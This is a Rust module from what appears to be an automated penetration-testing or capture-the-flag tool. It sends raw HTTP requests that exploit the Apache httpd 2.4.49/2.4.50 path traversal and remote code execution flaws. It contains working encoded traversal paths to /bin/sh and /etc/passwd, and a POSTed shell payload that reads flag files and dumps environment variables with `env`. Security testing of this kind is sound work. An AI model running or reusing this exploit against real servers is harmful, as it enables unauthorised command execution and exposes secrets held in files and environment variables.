//! Raw-path CVE probes.
//!
//! Apache httpd 2.4.49 normalises `.%2e` segments too late; the exploit path
//! must reach the wire without a client-side URL parser collapsing it. This
//! module speaks HTTP/1.1 over a raw socket for exactly those paths.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use chrono::Utc;
use serde_json::json;
use sha2::{Digest, Sha256};
use thiserror::Error;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpStream;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum CveProbeError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct CveProbeInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub target: String,
}

#[derive(Debug, Clone, Default)]
pub struct CveProbeSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

const CLI_PATHS: &[&str] = &[
    "/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh",
    "/cgi-bin/%2e%2e/%2e%2e/%2e%2e/%2e%2e/bin/sh",
    // CVE-2021-42013 (Apache 2.4.50): double-encoded traversal survives the
    // incomplete fix for 2.4.49.
    "/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh",
    "/cgi-bin/..%2f..%2f..%2f..%2fbin/sh",
];

const READ_PATHS: &[&str] = &[
    "/admin../flag.txt",
    "/admin..%2fflag.txt",
    "/admin..%2Fflag.txt",
    "/admin..%2f..%2f..%2fflag.txt",
    "/admin..%2f..%2f..%2f..%2fflag.txt",
    "/admin..%2f..%2fflag.txt",
    "/admin%2f..%2f..%2f..%2fflag.txt",
    "/admin..%2F..%2F..%2Fflag.txt",
    "/admin../..%2fflag.txt",
    "/cgi-bin/.%2e/.%2e/.%2e/.%2e/tmp/flag",
    "/cgi-bin/.%2e/.%2e/.%2e/.%2e/flag",
    "/cgi-bin/.%2e/.%2e/.%2e/.%2e/FLAG.txt",
    "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd",
    "/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/FLAG.txt",
    "/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/flag.txt",
    "/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/tmp/flag",
    "/cgi-bin/..%2f..%2f..%2f..%2fFLAG.txt",
];

const SHELL_COMMAND: &str =
    "echo Content-Type: text/plain; echo; cat /tmp/flag /flag /flag.txt /FLAG.txt /app/flag.txt 2>/dev/null; printenv FLAG; env";

pub async fn run(input: CveProbeInput) -> Result<CveProbeSummary, CveProbeError> {
    let target = Url::parse(&input.target)
        .map_err(|error| CveProbeError::Setup(format!("{}: {error}", input.target)))?;
    let host = target
        .host_str()
        .ok_or_else(|| CveProbeError::Setup("target has no host".to_string()))?
        .trim_matches(['[', ']'])
        .to_string();
    let port = target.port_or_known_default().unwrap_or(80);
    input.scope.check_url(&target)?;
    let ips: Vec<std::net::IpAddr> = tokio::net::lookup_host((host.as_str(), port))
        .await
        .map_err(|error| CveProbeError::Setup(format!("DNS: {error}")))?
        .map(|socket| socket.ip())
        .collect();
    input.scope.check_resolved(&host, &ips)?;

    let mut summary = CveProbeSummary::default();
    for path in CLI_PATHS.iter().chain(READ_PATHS.iter()) {
        if summary.attempted >= 12 {
            break;
        }
        input.budget.try_consume_requests(1)?;
        summary.attempted += 1;
        let response = match raw_http(
            &host,
            port,
            if CLI_PATHS.contains(path) {
                "POST"
            } else {
                "GET"
            },
            path,
            if CLI_PATHS.contains(path) {
                Some(SHELL_COMMAND)
            } else {
                None
            },
        )
        .await
        {
            Ok(response) => response,
            Err(error) => {
                summary.notes.push(format!("{path}: {error}"));
                continue;
            }
        };
        let Some(flag) = dh_core::flag::find_flag(&response) else {
            continue;
        };
        let finding = create_finding(&input, path, &flag, &response)?;
        summary.flag = Some(flag);
        summary.finding_id = Some(finding);
        return Ok(summary);
    }
    Ok(summary)
}

async fn raw_http(
    host: &str,
    port: u16,
    method: &str,
    path: &str,
    body: Option<&str>,
) -> Result<String, CveProbeError> {
    let address = if host.contains(':') {
        format!("[{host}]:{port}")
    } else {
        format!("{host}:{port}")
    };
    let mut stream = tokio::time::timeout(Duration::from_secs(5), TcpStream::connect(&address))
        .await
        .map_err(|_| CveProbeError::Setup("connect timeout".to_string()))??;
    stream.set_nodelay(true).ok();
    let body = body.unwrap_or("");
    let request = format!(
        "{method} {path} HTTP/1.1\r\nHost: {host}\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {}\r\nConnection: close\r\nUser-Agent: deadhand/{}\r\n\r\n{body}",
        body.len(),
        env!("CARGO_PKG_VERSION")
    );
    stream.write_all(request.as_bytes()).await?;
    let mut response = Vec::new();
    let read = tokio::time::timeout(Duration::from_secs(6), async {
        let mut buffer = [0_u8; 16_384];
        loop {
            let read = stream.read(&mut buffer).await?;
            if read == 0 {
                break;
            }
            response.extend_from_slice(&buffer[..read]);
            if response.len() > 2 * 1024 * 1024 {
                break;
            }
        }
        Ok::<usize, std::io::Error>(response.len())
    })
    .await
    .map_err(|_| CveProbeError::Setup("read timeout".to_string()))??;
    let _ = read;
    Ok(String::from_utf8_lossy(&response).to_string())
}

fn create_finding(
    input: &CveProbeInput,
    path: &str,
    flag: &str,
    response: &str,
) -> Result<FindingId, CveProbeError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| CveProbeError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("apache 2.4.49 path traversal/RCE via {path}"),
        class: VulnClass::Cve,
        cwe: Some("CWE-22".to_string()),
        endpoint_id: None,
        param: None,
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(
            "Encoded traversal reached /bin/sh through mod_cgi and executed an operating-system command."
                .to_string(),
        ),
        remediation: Some(
            "Upgrade Apache httpd to 2.4.51 or later; the 2.4.49 path normalisation flaw is remotely exploitable."
                .to_string(),
        ),
        evidence: Vec::new(),
        created_by: "cve-oracle".to_string(),
        validated_by: Some("cve-oracle".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({
        "path": path,
        "flag": flag,
        "response_preview": dh_distill::redact::redact(response).chars().take(8_192).collect::<String>(),
    });
    let bytes = serde_json::to_vec_pretty(&content)?;
    let file = input.evidence_dir.join(format!("cve-{}.json", finding.id));
    std::fs::write(&file, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: file.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "cve"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "cve-oracle",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag, "path": path}),
    )?;
    Ok(finding.id)
}
